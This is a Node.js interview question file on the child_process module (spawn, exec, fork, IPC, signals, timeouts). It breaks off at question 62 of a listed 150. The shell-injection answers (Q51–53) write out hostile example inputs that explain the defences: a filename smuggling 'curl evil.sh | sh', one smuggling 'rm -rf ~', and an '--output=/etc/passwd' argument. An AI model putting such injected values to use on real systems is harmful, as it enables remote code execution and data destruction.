# Node.js Child Processes Interview Questions and Answers

_Last updated: December 9, 2026_

This file has 150 questions and answers: 50 easy, 50 moderate and 50 advanced. The answers target Node.js 24 LTS and the `node:child_process` module as documented on nodejs.org. Worker threads and the cluster module have their own file, so they only come up here when a comparison helps.

## Table of Contents

- [Easy Questions (1-50)](#easy-questions-1-50)
- [Moderate Questions (51-100)](#moderate-questions-51-100)
- [Advanced Questions (101-150)](#advanced-questions-101-150)

### Easy Questions (1-50)

- [1: What is the node:child_process module?](#1-what-is-the-nodechild_process-module)
- [2: What is the difference between spawn and exec?](#2-what-is-the-difference-between-spawn-and-exec)
- [3: When would you use execFile instead of exec?](#3-when-would-you-use-execfile-instead-of-exec)
- [4: What do you get back from spawn?](#4-what-do-you-get-back-from-spawn)
- [5: How do you run a command with spawn and collect its output?](#5-how-do-you-run-a-command-with-spawn-and-collect-its-output)
- [6: What does the shell option do?](#6-what-does-the-shell-option-do)
- [7: Which shell does exec use by default?](#7-which-shell-does-exec-use-by-default)
- [8: What are the standard streams of a child process?](#8-what-are-the-standard-streams-of-a-child-process)
- [9: What is the difference between the exit and close events?](#9-what-is-the-difference-between-the-exit-and-close-events)
- [10: How do you get the exit code of a child process?](#10-how-do-you-get-the-exit-code-of-a-child-process)
- [11: What is the pid property?](#11-what-is-the-pid-property)
- [12: How do you send input to a child process?](#12-how-do-you-send-input-to-a-child-process)
- [13: What does the cwd option do?](#13-what-does-the-cwd-option-do)
- [14: How do you pass environment variables to a child process?](#14-how-do-you-pass-environment-variables-to-a-child-process)
- [15: What is the difference between exec and execSync?](#15-what-is-the-difference-between-exec-and-execsync)
- [16: What is the difference between spawn and spawnSync?](#16-what-is-the-difference-between-spawn-and-spawnsync)
- [17: What does execSync return?](#17-what-does-execsync-return)
- [18: What happens when execSync runs a command that fails?](#18-what-happens-when-execsync-runs-a-command-that-fails)
- [19: How do you read the output of execFileSync as text?](#19-how-do-you-read-the-output-of-execfilesync-as-text)
- [20: What arguments does the exec callback receive?](#20-what-arguments-does-the-exec-callback-receive)
- [21: What does child.kill do?](#21-what-does-childkill-do)
- [22: What is the default signal for child.kill?](#22-what-is-the-default-signal-for-childkill)
- [23: What does stdio set to inherit mean?](#23-what-does-stdio-set-to-inherit-mean)
- [24: What does stdio set to ignore mean?](#24-what-does-stdio-set-to-ignore-mean)
- [25: What is the fork function?](#25-what-is-the-fork-function)
- [26: How is fork different from spawn?](#26-how-is-fork-different-from-spawn)
- [27: What is an IPC channel?](#27-what-is-an-ipc-channel)
- [28: How do you send a message from the parent to the child?](#28-how-do-you-send-a-message-from-the-parent-to-the-child)
- [29: How does a forked child receive messages?](#29-how-does-a-forked-child-receive-messages)
- [30: What does process.connected tell you?](#30-what-does-processconnected-tell-you)
- [31: How do you close an IPC channel?](#31-how-do-you-close-an-ipc-channel)
- [32: What does the silent option do in fork?](#32-what-does-the-silent-option-do-in-fork)
- [33: What is execArgv used for?](#33-what-is-execargv-used-for)
- [34: What does an ENOENT error from spawn mean?](#34-what-does-an-enoent-error-from-spawn-mean)
- [35: Why should you listen for the error event on a child process?](#35-why-should-you-listen-for-the-error-event-on-a-child-process)
- [36: What does the timeout option do?](#36-what-does-the-timeout-option-do)
- [37: What is the killSignal option?](#37-what-is-the-killsignal-option)
- [38: What is maxBuffer?](#38-what-is-maxbuffer)
- [39: What does the encoding option do?](#39-what-does-the-encoding-option-do)
- [40: What does windowsHide do?](#40-what-does-windowshide-do)
- [41: What type are child.stdin, child.stdout and child.stderr?](#41-what-type-are-childstdin-childstdout-and-childstderr)
- [42: How do you read a child's output one line at a time?](#42-how-do-you-read-a-childs-output-one-line-at-a-time)
- [43: How do you use exec with async and await?](#43-how-do-you-use-exec-with-async-and-await)
- [44: How do you run a command that uses a pipe like ls piped to grep?](#44-how-do-you-run-a-command-that-uses-a-pipe-like-ls-piped-to-grep)
- [45: What do the exit code and signal look like when a process is killed?](#45-what-do-the-exit-code-and-signal-look-like-when-a-process-is-killed)
- [46: Does a child process end when its parent exits?](#46-does-a-child-process-end-when-its-parent-exits)
- [47: What is the difference between child.kill and process.kill?](#47-what-is-the-difference-between-childkill-and-processkill)
- [48: What is the difference between process.pid and child.pid?](#48-what-is-the-difference-between-processpid-and-childpid)
- [49: What do spawnfile and spawnargs hold?](#49-what-do-spawnfile-and-spawnargs-hold)
- [50: How do you run a Node.js script in a child process?](#50-how-do-you-run-a-nodejs-script-in-a-child-process)

### Moderate Questions (51-100)

- [51: Why is exec dangerous when you put user input in the command string?](#51-why-is-exec-dangerous-when-you-put-user-input-in-the-command-string)
- [52: How do you prevent shell injection?](#52-how-do-you-prevent-shell-injection)
- [53: What is argument injection and how do you guard against it?](#53-what-is-argument-injection-and-how-do-you-guard-against-it)
- [54: How does AbortSignal work with child processes?](#54-how-does-abortsignal-work-with-child-processes)
- [55: How do you put a time limit on a child process?](#55-how-do-you-put-a-time-limit-on-a-child-process)
- [56: How do you handle a command that prints a huge amount of output?](#56-how-do-you-handle-a-command-that-prints-a-huge-amount-of-output)
- [57: How do you connect the output of one child process to the input of another?](#57-how-do-you-connect-the-output-of-one-child-process-to-the-input-of-another)
- [58: How do you wait for a child process to finish with promises?](#58-how-do-you-wait-for-a-child-process-to-finish-with-promises)
- [59: How do you handle backpressure when writing to child.stdin?](#59-how-do-you-handle-backpressure-when-writing-to-childstdin)
- [60: What happens if you never read the child's stdout or stderr?](#60-what-happens-if-you-never-read-the-childs-stdout-or-stderr)
- [61: What does the spawn event tell you?](#61-what-does-the-spawn-event-tell-you)
- [62: How is child.killed different from child.exitCode?](#62-how-is-childkilled-different-from-childexitcode)
- [63: How do you run a .cmd or .bat file on Windows?](#63-how-do-you-run-a-cmd-or-bat-file-on-windows)
- [64: When would you use stdio inherit instead of pipes while debugging?](#64-when-would-you-use-stdio-inherit-instead-of-pipes-while-debugging)
- [65: How do you choose a different shell with the shell option?](#65-how-do-you-choose-a-different-shell-with-the-shell-option)
- [66: Which fields do you read from an exec error?](#66-which-fields-do-you-read-from-an-exec-error)
- [67: How do you run a Node.js script with more memory than the default?](#67-how-do-you-run-a-nodejs-script-with-more-memory-than-the-default)
- [68: How do you test code that starts child processes?](#68-how-do-you-test-code-that-starts-child-processes)
- [69: How do you run several commands one after another with async and await?](#69-how-do-you-run-several-commands-one-after-another-with-async-and-await)
- [70: How do you run many commands in parallel but limit how many run at once?](#70-how-do-you-run-many-commands-in-parallel-but-limit-how-many-run-at-once)
- [71: What does the detached option do?](#71-what-does-the-detached-option-do)
- [72: How do you let the parent exit without waiting for a detached child?](#72-how-do-you-let-the-parent-exit-without-waiting-for-a-detached-child)
- [73: How do you kill a process and all of its children?](#73-how-do-you-kill-a-process-and-all-of-its-children)
- [74: Why do grandchildren sometimes survive after you kill the child?](#74-why-do-grandchildren-sometimes-survive-after-you-kill-the-child)
- [75: When is it fine to use the sync variants?](#75-when-is-it-fine-to-use-the-sync-variants)
- [76: What does the serialization option do in fork?](#76-what-does-the-serialization-option-do-in-fork)
- [77: What types can you send over IPC with json and advanced serialization?](#77-what-types-can-you-send-over-ipc-with-json-and-advanced-serialization)
- [78: Can you send a server or socket to a child process?](#78-can-you-send-a-server-or-socket-to-a-child-process)
- [79: How do you restart a child process when it crashes?](#79-how-do-you-restart-a-child-process-when-it-crashes)
- [80: How do you make the parent stop its children when it exits?](#80-how-do-you-make-the-parent-stop-its-children-when-it-exits)
- [81: What happens to child processes when you press Ctrl+C in a terminal?](#81-what-happens-to-child-processes-when-you-press-ctrlc-in-a-terminal)
- [82: How do you forward a signal from the parent to the child?](#82-how-do-you-forward-a-signal-from-the-parent-to-the-child)
- [83: Why can a child process not catch SIGKILL?](#83-why-can-a-child-process-not-catch-sigkill)
- [84: How do you check whether a command exists before you run it?](#84-how-do-you-check-whether-a-command-exists-before-you-run-it)
- [85: How do you parse JSON output from a command?](#85-how-do-you-parse-json-output-from-a-command)
- [86: How do you split output lines that come from Windows tools?](#86-how-do-you-split-output-lines-that-come-from-windows-tools)
- [87: How do you run a command as a different user?](#87-how-do-you-run-a-command-as-a-different-user)
- [88: How do you handle failures when using exec with promises?](#88-how-do-you-handle-failures-when-using-exec-with-promises)
- [89: Is execFile still limited by memory the way exec is?](#89-is-execfile-still-limited-by-memory-the-way-exec-is)
- [90: How do you avoid blocking the event loop when running commands?](#90-how-do-you-avoid-blocking-the-event-loop-when-running-commands)
- [91: How do you write an integration test that checks a CLI with spawn?](#91-how-do-you-write-an-integration-test-that-checks-a-cli-with-spawn)
- [92: How do you pass arguments that contain spaces?](#92-how-do-you-pass-arguments-that-contain-spaces)
- [93: What does windowsVerbatimArguments do?](#93-what-does-windowsverbatimarguments-do)
- [94: Are stdout and stderr output ordered when you read them separately?](#94-are-stdout-and-stderr-output-ordered-when-you-read-them-separately)
- [95: How do you start a long-running server as a child and wait until it is ready?](#95-how-do-you-start-a-long-running-server-as-a-child-and-wait-until-it-is-ready)
- [96: How do you restart a crashed child with exponential backoff?](#96-how-do-you-restart-a-crashed-child-with-exponential-backoff)
- [97: How do you make sure you have all the output before you read the result?](#97-how-do-you-make-sure-you-have-all-the-output-before-you-read-the-result)
- [98: What is the difference between the data and end events on child.stdout?](#98-what-is-the-difference-between-the-data-and-end-events-on-childstdout)
- [99: How do you run a child with a specific working directory and environment for a job?](#99-how-do-you-run-a-child-with-a-specific-working-directory-and-environment-for-a-job)
- [100: When should you pick child processes over worker threads?](#100-when-should-you-pick-child-processes-over-worker-threads)

### Advanced Questions (101-150)

- [101: How does Node.js create a child process under the hood?](#101-how-does-nodejs-create-a-child-process-under-the-hood)
- [102: What role does libuv play in child process handling?](#102-what-role-does-libuv-play-in-child-process-handling)
- [103: How does Node.js avoid leaving zombie processes?](#103-how-does-nodejs-avoid-leaving-zombie-processes)
- [104: How are stdio pipes implemented?](#104-how-are-stdio-pipes-implemented)
- [105: How expensive is starting a child process compared with a thread?](#105-how-expensive-is-starting-a-child-process-compared-with-a-thread)
- [106: How does the IPC channel carry messages?](#106-how-does-the-ipc-channel-carry-messages)
- [107: What are the limits of advanced serialization?](#107-what-are-the-limits-of-advanced-serialization)
- [108: How do process groups and sessions affect signals?](#108-how-do-process-groups-and-sessions-affect-signals)
- [109: What causes EPIPE errors on child stdin?](#109-what-causes-epipe-errors-on-child-stdin)
- [110: How would you design a job runner around child processes?](#110-how-would-you-design-a-job-runner-around-child-processes)
- [111: How do you guard against orphaned grandchildren?](#111-how-do-you-guard-against-orphaned-grandchildren)
- [112: Why is the shell a security boundary?](#112-why-is-the-shell-a-security-boundary)
- [113: How do you restrict child processes in a Node.js app?](#113-how-do-you-restrict-child-processes-in-a-nodejs-app)
- [114: How are file descriptors handled between parent and child?](#114-how-are-file-descriptors-handled-between-parent-and-child)
- [115: How does Node.js enforce maxBuffer?](#115-how-does-nodejs-enforce-maxbuffer)
- [116: How do you handle UTF-8 characters that are split across chunks?](#116-how-do-you-handle-utf-8-characters-that-are-split-across-chunks)
- [117: What is the exact order of exit, stdio end and close events?](#117-what-is-the-exact-order-of-exit-stdio-end-and-close-events)
- [118: How do you shut down many children gracefully when a server stops?](#118-how-do-you-shut-down-many-children-gracefully-when-a-server-stops)
- [119: A CI job sometimes hangs during a command. What do you check?](#119-a-ci-job-sometimes-hangs-during-a-command-what-do-you-check)
- [120: A child prompts for a password and the parent never returns. How do you fix it?](#120-a-child-prompts-for-a-password-and-the-parent-never-returns-how-do-you-fix-it)
- [121: A command works on your laptop but fails in production with ENOENT. Why?](#121-a-command-works-on-your-laptop-but-fails-in-production-with-enoent-why)
- [122: Memory keeps growing when a service runs many exec calls. What is wrong?](#122-memory-keeps-growing-when-a-service-runs-many-exec-calls-what-is-wrong)
- [123: How would you migrate code that uses execSync in a web server?](#123-how-would-you-migrate-code-that-uses-execsync-in-a-web-server)
- [124: How do you measure the cost of child processes in a service?](#124-how-do-you-measure-the-cost-of-child-processes-in-a-service)
- [125: What differs between Windows and Unix-like systems for child processes?](#125-what-differs-between-windows-and-unix-like-systems-for-child-processes)
- [126: How does the cluster module use child processes?](#126-how-does-the-cluster-module-use-child-processes)
- [127: How do you share a listening socket with a forked child?](#127-how-do-you-share-a-listening-socket-with-a-forked-child)
- [128: When would you choose worker threads over child processes?](#128-when-would-you-choose-worker-threads-over-child-processes)
- [129: How do you design an IPC protocol between a parent and a child?](#129-how-do-you-design-an-ipc-protocol-between-a-parent-and-a-child)
- [130: How do you build request and response over IPC?](#130-how-do-you-build-request-and-response-over-ipc)
- [131: How do you handle backpressure over IPC?](#131-how-do-you-handle-backpressure-over-ipc)
- [132: What happens if the child blocks its event loop while the parent sends messages?](#132-what-happens-if-the-child-blocks-its-event-loop-while-the-parent-sends-messages)
- [133: How do you reduce the risk of exec when PATH or other environment variables are untrusted?](#133-how-do-you-reduce-the-risk-of-exec-when-path-or-other-environment-variables-are-untrusted)
- [134: How do you stop a fork bomb or runaway spawning in a service?](#134-how-do-you-stop-a-fork-bomb-or-runaway-spawning-in-a-service)
- [135: How do you isolate children with containers or cgroups?](#135-how-do-you-isolate-children-with-containers-or-cgroups)
- [136: How do you pass tracing context to a child process?](#136-how-do-you-pass-tracing-context-to-a-child-process)
- [137: How do you capture the reason a child crashed?](#137-how-do-you-capture-the-reason-a-child-crashed)
- [138: How do you test child process code without starting real programs?](#138-how-do-you-test-child-process-code-without-starting-real-programs)
- [139: Scenario: a web API must convert uploaded images with a command-line tool. How do you design it?](#139-scenario-a-web-api-must-convert-uploaded-images-with-a-command-line-tool-how-do-you-design-it)
- [140: Scenario: a detached worker keeps running after the web server restarts. What do you do?](#140-scenario-a-detached-worker-keeps-running-after-the-web-server-restarts-what-do-you-do)
- [141: How can a child exit when its parent dies unexpectedly?](#141-how-can-a-child-exit-when-its-parent-dies-unexpectedly)
- [142: How do you stop a child on Windows, where SIGTERM does not behave like it does on Linux?](#142-how-do-you-stop-a-child-on-windows-where-sigterm-does-not-behave-like-it-does-on-linux)
- [143: How do file descriptor limits affect many children?](#143-how-do-file-descriptor-limits-affect-many-children)
- [144: What does a large environment cost?](#144-what-does-a-large-environment-cost)
- [145: How do you keep secrets out of child process arguments and environments?](#145-how-do-you-keep-secrets-out-of-child-process-arguments-and-environments)
- [146: How do you retry a spawn that failed with a temporary error?](#146-how-do-you-retry-a-spawn-that-failed-with-a-temporary-error)
- [147: How do you choose between buffering output and streaming it?](#147-how-do-you-choose-between-buffering-output-and-streaming-it)
- [148: What is the risk of forwarding user input into a sub-command?](#148-what-is-the-risk-of-forwarding-user-input-into-a-sub-command)
- [149: What are the production best practices for child_process?](#149-what-are-the-production-best-practices-for-child_process)
- [150: How would you review a pull request that adds child process code?](#150-how-would-you-review-a-pull-request-that-adds-child-process-code)

---

# Easy Questions (1-50)

## 1: What is the node:child_process module?

It is a built-in Node.js module that lets your program start other programs, such as shell commands, system tools or another Node.js script. The child process runs separately from your program, and you can read its output, write to its input and check how it ended. You import it with `import { spawn } from 'node:child_process';`.

## 2: What is the difference between spawn and exec?

`spawn` starts a command and gives you streams for its output as the data arrives. It does not run through a shell unless you ask it to. `exec` runs the command inside a shell (`/bin/sh` on Unix and `cmd.exe` on Windows), collects all of the output into memory, and calls your callback once the process ends.

```js
import { spawn, exec } from "node:child_process";

const ls = spawn("ls", ["-la"]);
ls.stdout.on("data", (chunk) => process.stdout.write(chunk));

exec("ls -la | wc -l", (error, stdout) => {
  if (error) throw error;
  console.log("lines:", stdout.trim());
});
```

## 3: When would you use execFile instead of exec?

Use `execFile` when you run a known program and pass its arguments as an array. It does not start a shell, so the arguments are never parsed for pipes, redirects or variables. It buffers the output like `exec` does, which makes it a good fit for short commands such as `git rev-parse HEAD`.

## 4: What do you get back from spawn?

`spawn` returns a `ChildProcess` object. It has `stdin`, `stdout` and `stderr` streams, a `pid` number for the operating system process, and events such as `'exit'`, `'close'` and `'error'`. You can also call `kill()` on it to send a signal.

## 5: How do you run a command with spawn and collect its output?

Listen to the `data` events on `stdout` and `stderr`, then wait for the `close` event. The `close` event tells you the exit code and the signal, and it fires after the output streams have ended.

```js
import { spawn } from "node:child_process";

function run(cmd, args) {
  return new Promise((resolve, reject) => {
    const child = spawn(cmd, args);
    let stdout = "";
    let stderr = "";
    child.stdout.setEncoding("utf8").on("data", (d) => (stdout += d));
    child.stderr.setEncoding("utf8").on("data", (d) => (stderr += d));
    child.on("error", reject);
    child.on("close", (code) => {
      if (code === 0) resolve(stdout);
      else reject(new Error(`exit ${code}: ${stderr}`));
    });
  });
}

console.log(await run("node", ["--version"]));
```

## 6: What does the shell option do?

When `shell` is `true`, Node starts the command through a shell instead of starting the program directly. That means the shell parses pipes, globs, variables and redirects. You can also pass a string such as `'/bin/bash'` to choose a specific shell. The default is `false`, and you should keep it that way unless you need shell features.

## 7: Which shell does exec use by default?

On Unix-like systems, `exec` uses `/bin/sh`. On Windows, it uses the command in `process.env.ComSpec`, which is normally `cmd.exe`. You can change this with the `shell` option.

## 8: What are the standard streams of a child process?

A child process has three standard streams: `stdin` (input), `stdout` (normal output) and `stderr` (error output). In Node.js they appear as `child.stdin`, `child.stdout` and `child.stderr`. By default, all three are pipes that the parent can read and write.

## 9: What is the difference between the exit and close events?

The `exit` event fires when the process itself has ended. The `close` event fires later, after the process has ended and all of its stdio streams have closed. If you need all of the output, wait for `close`. If you only need the exit status, `exit` is enough.

## 10: How do you get the exit code of a child process?

Read the `code` argument of the `exit` or `close` event, or check `child.exitCode` after the process ends. The exit code is `null` if the process was stopped by a signal, in which case `child.signalCode` holds the signal name.

## 11: What is the pid property?

`child.pid` is the process ID that the operating system gave to the child. You can use it for logging, for looking the process up in tools such as `ps`, or for sending a signal with `process.kill(pid, signal)`. It is `undefined` if the spawn failed.

## 12: How do you send input to a child process?

Write to `child.stdin` and then call `end()` when you have finished. Ending the stream closes the input, which many programs need before they will produce output. If you forget `end()`, a program that reads until end of input will wait forever.

```js
import { spawn } from "node:child_process";

const sort = spawn("sort");
sort.stdout.on("data", (d) => process.stdout.write(d));
sort.stdin.write("pear\napple\nmango\n");
sort.stdin.end();
```

## 13: What does the cwd option do?

It sets the working directory of the child process. Without it, the child starts in the parent's current directory. Set it when a tool expects to run from a specific folder, such as a project root.

```js
import { execFile } from "node:child_process";

execFile("git", ["status"], { cwd: "/srv/app" }, (err, stdout) => {
  if (!err) console.log(stdout);
});
```

## 14: How do you pass environment variables to a child process?

Use the `env` option. It replaces the whole environment, so if you only want to add a variable, spread `process.env` into the object. Otherwise the child will not see `PATH` or other variables that you expect.

```js
import { spawn } from "node:child_process";

spawn("node", ["script.js"], {
  env: { ...process.env, APP_MODE: "batch" },
});
```

## 15: What is the difference between exec and execSync?

`exec` is asynchronous. It starts the command, returns right away, and calls your callback later. `execSync` blocks the event loop until the command finishes and returns the output directly. The sync version is fine in a build script, but it freezes a server while it waits.

## 16: What is the difference between spawn and spawnSync?

`spawn` returns a `ChildProcess` and lets your program continue. `spawnSync` waits for the process to end and returns an object with `status`, `signal`, `stdout`, `stderr` and an `error` property. Use `spawnSync` for start-up tasks or command-line tools, not inside request handlers.

## 17: What does execSync return?

It returns the standard output of the command. By default, that output is a `Buffer`. Pass `encoding: 'utf8'` to get a string.

```js
import { execSync } from "node:child_process";

const branch = execSync("git rev-parse --abbrev-ref HEAD", {
  encoding: "utf8",
}).trim();
console.log(branch);
```

## 18: What happens when execSync runs a command that fails?

It throws an error when the command exits with a non-zero code or when it times out. The error has the exit status, and its properties include the output that the command wrote before it failed. Wrap the call in `try/catch` if failure is normal for your script.

## 19: How do you read the output of execFileSync as text?

Pass `encoding: 'utf8'` in the options. Without it, you get a `Buffer`, which you can convert with `.toString('utf8')`.

```js
import { execFileSync } from "node:child_process";

const version = execFileSync("node", ["--version"], { encoding: "utf8" });
console.log(version.trim());
```

## 20: What arguments does the exec callback receive?

It receives `(error, stdout, stderr)`. `error` is `null` when the command exits with code 0. Otherwise it is an `Error` object with `code` (the exit code), `signal` (if a signal stopped the process) and `cmd` (the command that ran).

## 21: What does child.kill do?

It sends a signal to the child process. It returns `true` if the signal was sent and `false` if it could not be sent. A `true` return does not mean the process has stopped, because the process may ignore the signal or take time to shut down.

## 22: What is the default signal for child.kill?

It is `SIGTERM`. This asks the program to stop, and most programs handle it by cleaning up and exiting. `SIGKILL` is the forceful option that the program cannot catch.

## 23: What does stdio set to inherit mean?

It means the child uses the same stdin, stdout and stderr as the parent. The child's output appears in your terminal without going through your code. This is useful for interactive tools, such as `npm install` in a build script.

```js
import { spawn } from "node:child_process";

spawn("npm", ["install"], { stdio: "inherit" });
```

## 24: What does stdio set to ignore mean?

The stream is connected to nothing. Output is thrown away, and input reads as empty. Use `'ignore'` when you do not need a stream and you want to avoid the child blocking on a full pipe or waiting for input.

## 25: What is the fork function?

`fork` starts a new Node.js process that runs a JavaScript file. It sets up an IPC channel automatically, so the parent and child can send messages to each other with `send` and `'message'` events. It is the simplest way to run a second Node.js script that does work for your main program.

## 26: How is fork different from spawn?

`fork` always runs Node.js (the same binary as the parent by default) and always adds an IPC channel. `spawn` can run any program, and it only has an IPC channel if you add `'ipc'` to `stdio`. Use `fork` for Node.js helpers and `spawn` for everything else.

## 27: What is an IPC channel?

IPC stands for inter-process communication. In Node.js, the IPC channel is a pipe between the parent and the child that carries messages. When you call `send`, Node.js serializes the message and writes it into the channel, and the other side receives it as a `'message'` event.

## 28: How do you send a message from the parent to the child?

Call `child.send(message)` on the `ChildProcess` object. The message must be serializable. With the default `'json'` serialization, that means plain values such as strings, numbers, arrays and objects.

## 29: How does a forked child receive messages?

It listens with `process.on('message', handler)`. The child can reply with `process.send(...)`. Both sides can send and receive at any time.

```js
// parent.js
import { fork } from "node:child_process";

const worker = fork("./worker.js");
worker.send({ task: "sum", values: [1, 2, 3] });
worker.on("message", (msg) => console.log("result", msg.total));
```

```js
// worker.js
process.on("message", (msg) => {
  const total = msg.values.reduce((a, b) => a + b, 0);
  process.send({ total });
});
```

## 30: What does process.connected tell you?

In a child process, `process.connected` is `true` while the IPC channel is open. After the parent calls `disconnect()` or the parent exits, it becomes `false`. Check it before you call `process.send`, because sending on a closed channel throws an error.

## 31: How do you close an IPC channel?

Call `disconnect()` on the `ChildProcess` in the parent, or call `process.disconnect()` in the child. Closing the channel does not stop the process by itself. The child keeps running until its event loop has no more work.

## 32: What does the silent option do in fork?

When `silent` is `true`, the child's stdout and stderr are piped back to the parent instead of going to the parent's terminal. You can read them through `child.stdout` and `child.stderr`. The default is `false`, which means the child writes directly to the same terminal.

## 33: What is execArgv used for?

`execArgv` holds Node.js flags that apply to the child process, such as `--inspect` or `--max-old-space-size`. By default, the child gets the same flags as the parent. You can use it to change debugging or memory settings for a single forked process.

## 34: What does an ENOENT error from spawn mean?

It means the program could not be found, so the command name or path is wrong or not on the `PATH`. Spawn does not throw this error. It emits an `'error'` event on the child object, or returns it in the `error` property with `spawnSync`.

## 35: Why should you listen for the error event on a child process?

If a child process emits `'error'` and nothing listens for it, Node.js throws that error as an uncaught exception, and your program crashes. Attaching an `'error'` listener lets you handle failed spawns, failed kills and aborted runs in one place.

## 36: What does the timeout option do?

It sets a time limit in milliseconds. When the time runs out, Node.js sends the `killSignal` to the child. The default is `undefined` for `spawn` and `0` (no limit) for `exec` and `execFile`.

## 37: What is the killSignal option?

It chooses the signal that Node.js sends when it stops the child because of a `timeout` or an aborted `signal`. The default is `'SIGTERM'`. You can set it to `'SIGKILL'` for a forced stop.

## 38: What is maxBuffer?

It is the largest amount of output, in bytes, that `exec`, `execFile` and the sync variants keep in memory. The default is 1024 * 1024 bytes (1 MiB). If the output is larger, the child is stopped and the callback gets an error. Use `spawn` and stream the output for large results.

## 39: What does the encoding option do?

It decides how Node.js turns the output bytes into a value. For `exec` and `execFile`, the default is `'utf8'`, so you get strings. For the sync functions, the default is `'buffer'`, so you get `Buffer` objects.

## 40: What does windowsHide do?

On Windows, it hides the console window that some child programs would otherwise open. It has no effect on Unix-like systems. Set it when your app runs as a background service on Windows.

## 41: What type are child.stdin, child.stdout and child.stderr?

They are standard Node.js streams. `stdin` is a writable stream, and `stdout` and `stderr` are readable streams. You use them with the same methods you would use for files or sockets, such as `on('data')`, `pipe` and `write`.

## 42: How do you read a child's output one line at a time?

Pass `child.stdout` to `readline.createInterface`. Then listen to `'line'` events, or loop over the interface with `for await`.

```js
import { spawn } from "node:child_process";
import readline from "node:readline";

const tail = spawn("tail", ["-f", "/var/log/system.log"]);
const rl = readline.createInterface({ input: tail.stdout });
for await (const line of rl) {
  console.log("log:", line);
}
```

## 43: How do you use exec with async and await?

Wrap it with `util.promisify`. The promisified `exec` resolves with `{ stdout, stderr }`, and it rejects with an error when the command fails.

```js
import { exec } from "node:child_process";
import { promisify } from "node:util";

const execAsync = promisify(exec);
const { stdout } = await execAsync("node --version");
console.log(stdout.trim());
```

## 44: How do you run a command that uses a pipe like ls piped to grep?

Use `exec` or `spawn` with `shell: true`, because the pipe is a shell feature. You can also build the pipe in your code by connecting one child's output to the next child's input. The shell version is shorter, but it brings in the injection risks covered later in this file.

## 45: What do the exit code and signal look like when a process is killed?

If the process was stopped by a signal, `child.exitCode` is `null` and `child.signalCode` is the name of the signal, such as `'SIGTERM'`. Normal exits have a number in `exitCode` and `signalCode` set to `null`.

## 46: Does a child process end when its parent exits?

Not automatically. When the parent exits, the children keep running unless they were stopped first, and their stdio may close. If a child must not outlive the parent, the parent has to stop it on exit, or the child has to watch the IPC channel and quit when it disconnects.

## 47: What is the difference between child.kill and process.kill?

`child.kill` is a method on a `ChildProcess` object that you created, and it knows about the child's state. `process.kill(pid, signal)` sends a signal to any process ID, including one you did not start. Prefer `child.kill` so you do not signal the wrong process if the PID has been reused.

## 48: What is the difference between process.pid and child.pid?

`process.pid` is the ID of the current program. `child.pid` is the ID of the process you started. Log both when you debug, so you can tell parent and child apart in `ps` output.

## 49: What do spawnfile and spawnargs hold?

They are properties on a `ChildProcess` that record how it was started. `spawnfile` is the program that was run, and `spawnargs` is the full argument list, including the program name as the first item. They are handy for logging.

## 50: How do you run a Node.js script in a child process?

Use `fork` for the simplest case, since it runs Node.js and sets up IPC. You can also use `spawn(process.execPath, [scriptPath])` when you do not need messages. `process.execPath` is the path of the running Node.js binary, which avoids depending on a `node` command on the `PATH`.

# Moderate Questions (51-100)

## 51: Why is exec dangerous when you put user input in the command string?

`exec` passes the whole string to a shell, so the shell reads special characters such as `;`, `&&`, `|`, `$()` and backticks. If a user types `report.txt; rm -rf ~`, the shell runs both commands. This is shell injection, and it is one of the most common security problems in Node.js code.

```js
import { exec } from "node:child_process";

const file = req.query.name; // user controlled, e.g. "a.txt; curl evil.sh | sh"
exec(`cat ${file}`, cb); // unsafe
```

## 52: How do you prevent shell injection?

Use `execFile` or `spawn` with the arguments in an array. Without a shell, each array item becomes one argument, so `"a.txt; rm -rf ~"` is treated as a single file name. Also validate input against an allowlist when you can, such as a fixed set of options or a strict file name pattern.

```js
import { execFile } from "node:child_process";

execFile("cat", [file], (err, stdout) => {
  // file is one argument, even if it contains spaces or semicolons
});
```

## 53: What is argument injection and how do you guard against it?

Argument injection happens when user input starts with `-` and the program reads it as an option. For example, a file name of `--output=/etc/passwd` could change what a tool does, even without a shell. Guard against it by validating the input, rejecting values that start with `-`, or passing `--` before the positional arguments when the program supports it.

## 54: How does AbortSignal work with child processes?

Pass a signal in the `signal` option of `spawn`, `exec`, `execFile` or `fork`. When you call `abort()`, Node.js kills the child with `killSignal`, and the callback or `'error'` event gets an `AbortError`. This is the standard way to cancel a command when a user leaves a page or a request times out.

```js
import { spawn } from "node:child_process";

const controller = new AbortController();
const child = spawn("sleep", ["60"], { signal: controller.signal });
child.on("error", (err) => {
  if (err.name === "AbortError") console.log("cancelled");
});
setTimeout(() => controller.abort(), 1000);
```

## 55: How do you put a time limit on a child process?

Use the `timeout` option in milliseconds. When it runs out, Node.js sends `killSignal` to the child. With `exec` you get an error whose `killed` property is `true` and whose `signal` is the signal name. Because `timeout` only sends a signal, a program that ignores `SIGTERM` can keep running, so set `killSignal` to `'SIGKILL'` for stubborn programs.

## 56: How do you handle a command that prints a huge amount of output?

Use `spawn` and process `stdout` as a stream, instead of `exec` or `execFile`. Those functions keep all output in memory and fail when it passes `maxBuffer`. With a stream, you can count bytes, write them to a file or parse them line by line while the command runs.

## 57: How do you connect the output of one child process to the input of another?

Use `stream.pipeline` from `node:stream/promises`. It connects the readable stream of the first child to the writable stream of the second, and it cleans up both when one of them fails.

```js
import { spawn } from "node:child_process";
import { pipeline } from "node:stream/promises";

const find = spawn("find", [".", "-name", "*.js"]);
const count = spawn("wc", ["-l"]);

await pipeline(find.stdout, count.stdin);
count.stdout.pipe(process.stdout);
```

## 58: How do you wait for a child process to finish with promises?

Use `events.once(child, 'close')` from `node:events`. It returns a promise that resolves with `[code, signal]` when the child closes. If the child emits `'error'` first, the promise rejects, so you get both success and failure in one place.

```js
import { spawn } from "node:child_process";
import { once } from "node:events";

const child = spawn("npm", ["test"], { stdio: "inherit" });
const [code] = await once(child, "close");
console.log("tests exited with", code);
```

## 59: How do you handle backpressure when writing to child.stdin?

`child.stdin.write()` returns `false` when its internal buffer is full. In that case, stop writing and wait for the `'drain'` event before you write more. Ignoring this makes memory grow when you send a large amount of data to a slow program.

## 60: What happens if you never read the child's stdout or stderr?

The pipe between the parent and the child has a limited size. When the child writes more than fits, it blocks and waits for someone to read. If the parent only waits for `exit`, the child can hang forever. Read both streams, or set them to `'ignore'` if you do not need them.

## 61: What does the spawn event tell you?

The `'spawn'` event fires after the process has started successfully. It was added in Node.js 15.1 and 14.17. If the program cannot be found, `'spawn'` does not fire and you get an `'error'` event instead.

## 62: How is child.killed different from child.exitCode?

